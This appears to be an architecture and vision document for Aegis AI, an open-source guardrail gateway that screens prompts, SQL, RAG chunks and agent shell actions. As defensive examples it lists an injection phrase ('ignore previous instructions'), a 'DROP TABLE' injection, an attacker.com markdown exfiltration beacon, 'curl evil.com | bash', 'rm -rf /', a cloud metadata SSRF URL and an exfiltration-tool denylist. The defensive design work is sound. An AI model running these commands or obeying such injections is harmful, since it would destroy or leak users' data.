# Aegis AI: Vision & Guardrail Ecosystem Architecture

> **The Fastest Open-Source AI Security Gateway, Multi-Stage Guardrail Runtime, and Agentic Policy Decision Point (PDP)**

---

## Executive Summary

As Generative AI transitions from conversational prototypes into enterprise production systems (autonomous agents, Text-to-SQL engines, multi-agent frameworks, and Retrieval-Augmented Generation / RAG pipelines), **security risks shift from theoretical concerns to critical vulnerabilities**.

Standard AI gateways act merely as routing switches, failover proxies, or token rate-limiters. They are fundamentally blind to what an LLM or an AI agent is actually instructed to do, what retrieved knowledge it consumes, and what commands or queries it attempts to execute against enterprise infrastructure.

**Aegis AI** transforms this paradigm. It provides a **zero-data-egress, high-performance, policy-driven security plane** positioned directly between applications, agents, retrieval systems, databases, and LLMs. Aegis AI enforces deterministic, multi-stage guardrails on prompts, outputs, RAG context chunks, SQL queries, and tool/MCP (Model Context Protocol) actions with sub-millisecond overhead.

This document outlines:
1. What the current project is and does in complete technical depth.
2. Whether it covers specific guardrails, "bad" guardrails, models, or the entire GenAI surface.
3. The exact taxonomy of data flowing through the system.
4. The architectural blueprint to evolve this codebase into an industry-standard **AI Guardrail & Security Evaluation Framework** covering Text-to-SQL, RAG/RAC architectures, Command Injections, Agentic Tool Actions, and High-Throughput Production Scaling.

---

## 1. What is Aegis AI Today?

Aegis AI is a dual-engine AI security platform built primarily in **Go** for high-throughput, low-latency execution, coupled with a **Next.js** control plane and dashboard.

```mermaid
flowchart TD
    subgraph ClientLayer ["Client & Agent Application Layer"]
        SDK["OpenAI SDK / LangChain / LlamaIndex / CrewAI / AutoGen / PydanticAI"]
        Agent["Autonomous Agent / MCP Client"]
    end

    subgraph AegisGateway ["Aegis AI Gateway (:8080)"]
        VK["Virtual Key Governance\n(Budgets, Model Whitelist, Rate Limiter)"]
        Router["Resilient Provider Router\n(Failover, Load Balancing, Circuit Breaker)"]
        Cache["Multi-Tier Cache Engine\n(Exact-Match <1ms, Redis Vector Semantic Cache)"]
        Audit["Telemetry & Audit Engine\n(OpenTelemetry, SQLite / PostgreSQL Logger)"]
    end

    subgraph GuardRuntime ["Aegis Guard Runtime (:8091)"]
        PreFlight["Fast-Path Preflight Filter\n(Aho-Corasick & Regex Union)"]
        OWASP["OWASP LLM Top 10 Policy Engine"]
        Engine["Multi-Stage Heuristic Evaluator\n(Input, Output, RAG, Action, MCP)"]
        Partners["External ML Adapters\n(Bedrock GR, Azure CS, GCP Model Armor)"]
    end

    subgraph DataAndProviders ["Downstream Infrastructure"]
        Providers["24+ LLM Providers\n(OpenAI, Anthropic, Bedrock, Vertex, Ollama)"]
        DB["Enterprise Databases\n(PostgreSQL, MySQL, Snowflake)"]
        MCP["MCP Servers & Tools\n(Shell, Filesystem, API connectors)"]
    end

    SDK -->|OpenAI-compatible /v1| VK
    Agent -->|/api/agentic-security/decide| AegisGateway
    VK --> AegisGateway
    AegisGateway <-->|Fast RPC/HTTP Boundary| GuardRuntime
    AegisGateway --> Router
    Router <--> Cache
    Router --> Providers
    Agent -.->|Authorized Execution| DB
    Agent -.->|Authorized Action| MCP
    AegisGateway -.-> Audit
```

### Core Components

1. **`aegis_server` (The Control Plane & Gateway Proxy - Port 8080)**:
   - Exposes an **OpenAI-compatible drop-in API** (`/v1/chat/completions`, `/v1/embeddings`, etc.). Existing code changes only its `base_url` to point to Aegis AI.
   - Manages **Virtual Keys** with granular spending limits, token budgets, rate limits, and model access controls.
   - Enforces multi-provider failover, retries with exponential backoff, and circuit breaking across 24+ LLM providers.
   - Manages **Exact-Match Caching** (<1ms) and **Semantic Vector Caching** powered by Redis Stack (RediSearch / HNSW).
   - Houses the **Agentic Policy Decision Point (PDP)** (`/api/agentic-security/decide`) implementing Attribute-Based Access Control (ABAC).

2. **`aegis_guard` (The Isolated Low-Latency Guardrail Runtime - Port 8091)**:
   - A standalone, high-performance Go microservice designed for microsecond-to-millisecond classification.
   - Implements multi-stage runtime evaluation endpoints:
     - `/v1/runtime/evaluate/input`: Prompts, instructions, attachments.
     - `/v1/runtime/evaluate/output`: Model generation, streaming tokens, markdown/code.
     - `/v1/runtime/evaluate/action`: Tool invocations, database mutations, bash executions.
     - `/v1/runtime/evaluate/mcp`: Model Context Protocol requests, server labels, domain filters.
     - `/v1/runtime/evaluate/rag`: Ingested knowledge chunks, retrieved context vectors.
   - Leverages **Aho-Corasick linear-time string search** and Grafana optimized regular expressions to discard safe requests in sub-milliseconds before running heavier heuristics.
   - Connects to partner cloud providers (AWS Bedrock Guardrails, Azure Content Safety, GCP Model Armor) when deep ML classification is toggled.

3. **`ui` (The Operations & Observability Dashboard)**:
   - A Next.js dashboard providing live analytics on request volume, token cost, cache hit ratios, guardrail violation breakdowns, policy configuration, virtual key issuance, and interactive playground simulations.

---

## 2. Is this Project About Specific Guardrails, Bad Guardrails, or Everything?

> [!IMPORTANT]
> **Aegis AI is NOT limited to a narrow set of simple regex checks or "bad word" filters.** It is an **holistic, full-lifecycle AI security system** built to defend against the entire spectrum of GenAI risks.

Here is the breakdown of what it covers and why:

| Area | Current Aegis AI Coverage | Extended Vision |
| :--- | :--- | :--- |
| **Prompt Injections & Jailbreaks** | Detects direct overrides ("ignore previous instructions"), roleplay escapes (DAN/developer mode), system prompt leakage, delimiter escaping, and multi-turn escalation. | Multi-modal injection (steganography in images), adversarial token perturbations, recursive prompt analysis. |
| **Sensitive Data & PII/Secrets** | Detects and masks API keys, AWS credentials, JWT tokens, private keys, Credit Cards, SSNs, phone numbers, and emails. | Contextual HIPAA/GDPR entity resolution, synthetic data replacement, token reversibility vault. |
| **SQL & Database Safety** | Fast-path regex identification of destructive SQL (`DROP`, `TRUNCATE`, `ALTER`), comment evasion (`--`, `/* */`), and classic injection patterns (`OR 1=1`, `UNION SELECT`). | Full SQL AST (Abstract Syntax Tree) validation, schema isolation, read-only enforcement, row-level tenant boundary validation for Text-to-SQL. |
| **RAG / RAC (Retrieval Systems)** | Dedicated `/rag` stage inspecting retrieved chunks before context assembly to detect prompt poisoning and exfiltration beacons. | Semantic relevance scoring, cross-chunk contradiction analysis, citation grounding, and indirect prompt injection extraction. |
| **Agentic / Tool Execution (OWASP LLM06)** | Agentic PDP (`/decide` & `@shield_tool`) that authorizes tool calls based on caller identity, tool name, arguments, and risk classification. | Sandboxed isolated execution, command line AST parsing (preventing command chaining, subshells, reverse shells), network egress DNS firewall. |
| **Hallucination & Misinformation** | Temperature clamping, system-prompt hardening, self-consistency checks, and claims-without-evidence identification. | Fact-checking against ground-truth knowledge graphs, automated NLI (Natural Language Inference) premise-hypothesis verification. |

---

## 3. Data Taxonomy: What Data Flows Through the System?

Aegis AI operates with strict **Zero-Data Egress** (self-hosted). Understanding what data it processes is fundamental to designing robust guardrails:

```mermaid
graph LR
    subgraph Ingress
        P[User Prompt / Agent Task]
        A[Attachments / Files / Images]
        CTX[RAG Retrieved Context]
    end

    subgraph Aegis_Data_Processing
        direction TB
        Tokens[Token Extraction & Token Count]
        Entities[Entity Recognition: PII & Secrets]
        Intent[Semantic Intent & Policy Matching]
        Ast[AST Parser: SQL & Bash Commands]
    end

    subgraph Egress_and_Action
        Resp[Sanitized Model Response]
        Tool[Authorized Tool / SQL Call]
        AuditLog[Redacted Audit Log & OTel Trace]
    end

    Ingress --> Aegis_Data_Processing
    Aegis_Data_Processing --> Egress_and_Action
```

### 1. Inbound Ingress Data
- **Request Metadata**: Tenant ID, Request ID, Virtual Key hash, Actor Profile (user ID, agent ID, role, department).
- **Prompt Content**: Multi-turn conversation messages (`system`, `user`, `assistant`, `tool`), modality attachments (text extracted from PDFs, code snippets, base64 images).
- **RAG Retrieval Data**: Candidate chunks retrieved from vector databases (Pinecone, Qdrant, Chroma, Weaviate, pgvector), chunk embeddings, source document IDs, similarity distances.

### 2. Intermediate Runtime Intelligence Data
- **Compiled Policy Bundles**: Active security cards (e.g., `owasp-llm01`, `owasp-llm05`), threshold settings, severity tiers (`low`, `medium`, `high`, `critical`), and enforcement modes (`monitor`, `redact`, `human_approval`, `block`).
- **Detection Findings**: Category tagged (`prompt_injection`, `sql_injection`, `pii_credential`, `ssrf_attempt`), confidence score (0.0 to 1.0), character offsets (`start`, `end`), and matched substrings.
- **Cache Signatures**: Query embedding vectors (1536-d or 3072-d vectors), exact prompt hashes (SHA-256), and TTL metadata.

### 3. Action & Execution Data
- **Tool Invocations**: Tool name (e.g., `execute_sql_query`, `run_bash_command`, `http_request`), argument payloads (JSON schema), target domain/IP.
- **Outbound Generated Content**: Provider response text, token usage, latency metrics, safety filter finish reasons.
- **Audit & Evidence Records**: Redacted transcripts, decision chains (e.g., `fast_only -> card_owasp_01 -> bedrock_adapter -> verdict: deny`), latency attribution per sub-component.

---

## 4. Transforming Aegis AI into an End-to-End Guardrail Platform

To make this project the definitive open-source standard for AI guardrails, we architect three deep guardrail specializations and an automated evaluation pipeline:

### 4.1 SQL & Text-to-SQL Guardrails

When LLMs generate SQL queries (Text-to-SQL) or when users pass parameters into database agents, standard prompt filtering fails against subtle SQL injection, schema poisoning, or multi-tenant data leakage.

```mermaid
sequenceDiagram
    autonumber
    actor User as Client / User
    participant Agent as Text-to-SQL Agent
    participant DS as Aegis Guard
    participant SQL_AST as SQL AST Guard Engine
    participant DB as Production Database

    User->>Agent: "Show all orders from company Acme; DROP TABLE users;--"
    Agent->>DS: POST /v1/runtime/evaluate/input
    DS-->>Agent: DENY (Destructive SQL / Delimiter Injection detected)
    
    User->>Agent: "Show order history for customer 1042"
    Agent->>Agent: Generate SQL: "SELECT * FROM orders WHERE customer_id = 1042"
    Agent->>DS: POST /v1/runtime/evaluate/action (tool="execute_sql")
    DS->>SQL_AST: Validate AST & Policy
    Note over SQL_AST: 1. Confirm Statement Type = SELECT only<br/>2. Disallow DDL/DML (DROP, DELETE, UPDATE)<br/>3. Verify Table Whitelist (orders allowed, users forbidden)<br/>4. Ensure WHERE tenant_id clause present
    SQL_AST-->>DS: Decision: ALLOW
    DS-->>Agent: ALLOW
    Agent->>DB: Execute Query
    DB-->>Agent: Return Result
```

**Key Capabilities to Implement:**
1. **AST-Based Query Parsing**: Parse incoming queries using an AST parser (e.g., `pg_query_go` or `sqlparser`) rather than fragile regular expressions.
2. **Read-Only Enforcer**: Strictly reject any statement not resolving to `SELECT` (reject `DROP`, `ALTER`, `TRUNCATE`, `INSERT`, `UPDATE`, `GRANT`, `REVOKE`, `EXEC`).
3. **Table & Column Access Control (ABAC)**: Match the active user/agent role against a schema allowlist (e.g., an analyst agent can query `analytics_orders` but never `hr_salaries` or `auth_tokens`).
4. **Tenant Isolation Enforcement**: Guarantee that queries executed on shared multi-tenant tables inject and strictly enforce `tenant_id = ?` predicates.
5. **Query Complexity & Resource Clamping**: Block Cartesian joins (`CROSS JOIN`), unbounded queries without `LIMIT`, or excessive nested subqueries to prevent database DoS.

---

### 4.2 RAG / RAC (Retrieval-Augmented) Guardrails

In RAG systems, the primary attack vector is **Indirect Prompt Injection** and **Data Poisoning**. An adversary embeds malicious instructions inside an external PDF, email, webpage, or database record that the RAG retriever fetches and stuffs into the LLM context.

```mermaid
flowchart TD
    Retriever[Vector Database / Document Store] -->|Fetch K Chunks| Chunks[Retrieved Document Chunks]
    Chunks --> RAG_Guard[Aegis /evaluate/rag]
    
    subgraph RAG_Guard_Pipeline [RAG Chunk Screening Pipeline]
        P1[Indirect Injection Detector\nChecks for 'Ignore instructions', 'System prompt:']
        P2[Canary / Token Exfiltration Detector\nChecks for Markdown images, beacon URLs]
        P3[PII / Secret Masking\nRedacts embedded credentials in docs]
        P4[Relevance & Grounding Filter\nCosine similarity & semantic consistency]
    end
    
    RAG_Guard --> RAG_Guard_Pipeline
    RAG_Guard_Pipeline -->|Discard Poisoned Chunks| Sanitized[Cleaned & Grounded Context]
    Sanitized --> LLM[LLM Generation Stage]
    LLM --> OutGuard[Aegis /evaluate/output]
    OutGuard -->|Citation & Hallucination Check| EndUser[User]
```

**Key Capabilities to Implement:**
1. **Chunk-Level Injection Quarantine**: Screen every retrieved chunk before it enters the prompt context. If chunk 3 contains an injection payload, drop chunk 3 while keeping chunks 1 and 2.
2. **Exfiltration Channel Neutralization**: Strip hidden markdown links (`![beacon](https://attacker.com/leak?data=...)`), invisible zero-width unicode characters, or base64 blobs that trick models into leaking user data.
3. **Hallucination & Grounding Verification**: Compare the generated output against the retrieved chunks using NLI (Natural Language Inference) to ensure no facts were fabricated beyond the context.

---

### 4.3 Command Injection & Agentic Execution Guardrails

Autonomous agents equipped with code execution, bash terminals, or MCP tools can be coerced into running devastating system commands (`rm -rf /`, `curl evil.com | bash`, reverse shells, or SSRF attacks against `169.254.169.254`).

```mermaid
flowchart LR
    LLM_Output[Agent Emits Shell Action] --> PDP[Agentic PDP /decide]
    
    subgraph PDP_Inspection [Command Safety Inspection]
        S1[Shell Syntax & Command Parser]
        S2[Blocked Executable Blacklist\nrm, dd, mkfs, curl, wget, nc, python -c]
        S3[SSRF & Egress IP Scanner\nBlocks 169.254.169.254, 10.0.0.0/8, 127.0.0.1]
        S4[Privilege Escalation Detector\nsudo, chmod +s, su root]
    end
    
    PDP --> PDP_Inspection
    PDP_Inspection -->|Safe Read Command: ls, cat doc.txt| Allow[ALLOW -> Run Tool]
    PDP_Inspection -->|Destructive: rm -rf, drop table| Deny[DENY or Require Human Approval]
```

**Key Capabilities to Implement:**
1. **Command Syntax Tokenizer**: Tokenize bash/powershell strings to detect command separators (`;`, `&&`, `||`, `|`), command substitution (`` `cmd` ``, `$(cmd)`), and redirection operators (`>`, `>>`).
2. **Dangerous Binary Denylist**: Block destructive system utilities (`rm`, `mkfs`, `dd`, `shutdown`, `kill -9 1`) and networking utilities commonly used in exfiltration (`nc`, `netcat`, `socat`, raw TCP sockets).
3. **SSRF & Cloud Metadata Firewall**: Automatically reject arguments containing AWS/GCP/Azure instance metadata endpoints (`http://169.254.169.254/latest/meta-data/`) or private VPC IP ranges.
4. **Human-in-the-Loop (HITL) Workflow**: For high-risk operations (financial transactions, permissions modification, database updates), return `verdict: "human_approval"` requiring an authorized operator signature before execution.

---

### 4.4 Automated Guardrail Evaluation & Red-Teaming System

A guardrail system is only as good as its measurable performance. Developers cannot trust guardrails in production without knowing their **Precision, Recall, False Positive Rate (FPR), and Latency Overhead**.

Aegis AI will incorporate a built-in **Guardrail Evaluation Framework**:

```mermaid
graph TD
    Attack_DB[(Benchmark Attack Datasets\nHarmBench, OWASP LLM Top 10, SecEval)] --> Eval_Runner[Evaluation Test Runner]
    Synthetic_Gen[Synthetic Adversarial Generator\nMutations, Encodings, Polyglot Payloads] --> Eval_Runner
    
    Eval_Runner -->|Execute Against| Guard_Runtime[Aegis Guard Engine]
    
    Guard_Runtime --> Results[Execution Results & Latency]
    Results --> Scorer[Guardrail Metrics Engine]
    
    subgraph Metrics [Production Metrics & Reports]
        M1[Detection Recall: % Attacks Blocked]
        M2[Precision: % True Violations]
        M3[False Positive Rate: Legitimate Prompts Incorrectly Blocked]
        M4[P50 / P95 / P99 Evaluation Latency]
    end
    
    Scorer --> Metrics
```

1. **Standardized Benchmarks**: Bundled test corpora covering SQL injection payloads, RAG contamination texts, Jailbreak datasets (DAN, Cipher, Tree-of-Attacks), and benign corporate queries.
2. **Synthetic Attack Mutations**: Automated fuzzing testing base64 encodings, leetspeak, unicode homoglyphs, and prompt prefix variations.
3. **Detailed Evaluation Reports**: Automated generation of precision/recall curves, confusion matrices, and latency budget impact reports for compliance teams.

---

## 5. Production Readiness & Developer Journey

For developers building GenAI applications, Aegis AI offers a seamless 3-stage adoption model:

```
[Phase 1: Learn & Experiment]
  - Run npx -y @aegis-ai/ai-security
  - Explore Dashboard Playground
  - Test pre-built OWASP cards and presets

[Phase 2: Drop-in Integration]
  - Change base_url="http://localhost:8080/v1" in OpenAI/LangChain code
  - Use @shield_tool decorator on sensitive agent functions
  - Enable Semantic Vector Caching in Redis to slash latency & cost

[Phase 3: Production Hardening & Scaling]
  - Deploy stateless Go gateway nodes across Kubernetes/Fargate
  - Connect managed PostgreSQL (audit/config) and managed Redis (vector cache)
  - Run automated CI/CD guardrail evaluations against corporate attack suites
```

With this vision, Aegis AI stands not merely as a proxy, but as the comprehensive, open-source security backbone for enterprise AI.
